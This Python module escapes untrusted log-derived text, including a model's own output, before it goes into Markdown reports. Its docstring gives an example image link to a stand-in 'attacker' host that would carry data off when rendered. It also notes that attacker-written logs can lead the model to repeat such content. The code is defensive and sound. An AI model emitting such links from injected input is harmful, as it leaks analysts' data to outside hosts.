"""Make untrusted text safe to place in Markdown.

Host names, account names, rule titles, field values and the model's own sentences
all come from log data an attacker can write (the model can repeat whatever the log
says). Pasted into Markdown as they are, they can do more than look odd:

- `![x](http://attacker/?q=...)` is fetched by most Markdown viewers the moment the
  report is opened, which carries data off the machine (run-time network stays on
  loopback, and a report is read on analysts' machines too);
- raw HTML such as `<img src=...>` does the same in renderers that allow HTML;
- a `|` breaks a table row, and a backtick ends a code span early so the rest of the
  value is rendered as Markdown again.

Everything here is pure and deterministic: the same text always gives the same bytes.
"""

from __future__ import annotations

import re

# Characters with a meaning in CommonMark / GFM inline syntax, plus `|` for tables.
_MARKDOWN_SPECIAL = re.compile(r"([\\`*_{}\[\]()#+!|~>])")
_LINE_BREAKS = re.compile(r"\s*[\r\n]+\s*")


def md_escape(text: str) -> str:
    """Untrusted text as literal Markdown: no links, images, HTML, emphasis or table breaks."""
    flat = _LINE_BREAKS.sub(" ", str(text))
    escaped = flat.replace("&", "&amp;").replace("<", "&lt;")
    return _MARKDOWN_SPECIAL.sub(r"\\\1", escaped)


def md_code(text: str) -> str:
    """An inline code span that no backtick inside the text can close early.

    CommonMark: a span opened by N backticks ends at the next run of exactly N, so the
    fence is one longer than the longest run in the text, padded with spaces when the
    text starts or ends with a backtick. Line breaks are folded so the span stays on
    one line. Code spans render HTML and Markdown literally, so nothing else is needed.
    """
    flat = _LINE_BREAKS.sub(" ", str(text))
    longest = max((len(run) for run in re.findall(r"`+", flat)), default=0)
    fence = "`" * (longest + 1)
    pad = " " if flat.startswith("`") or flat.endswith("`") or not flat.strip() else ""
    return f"{fence}{pad}{flat}{pad}{fence}"
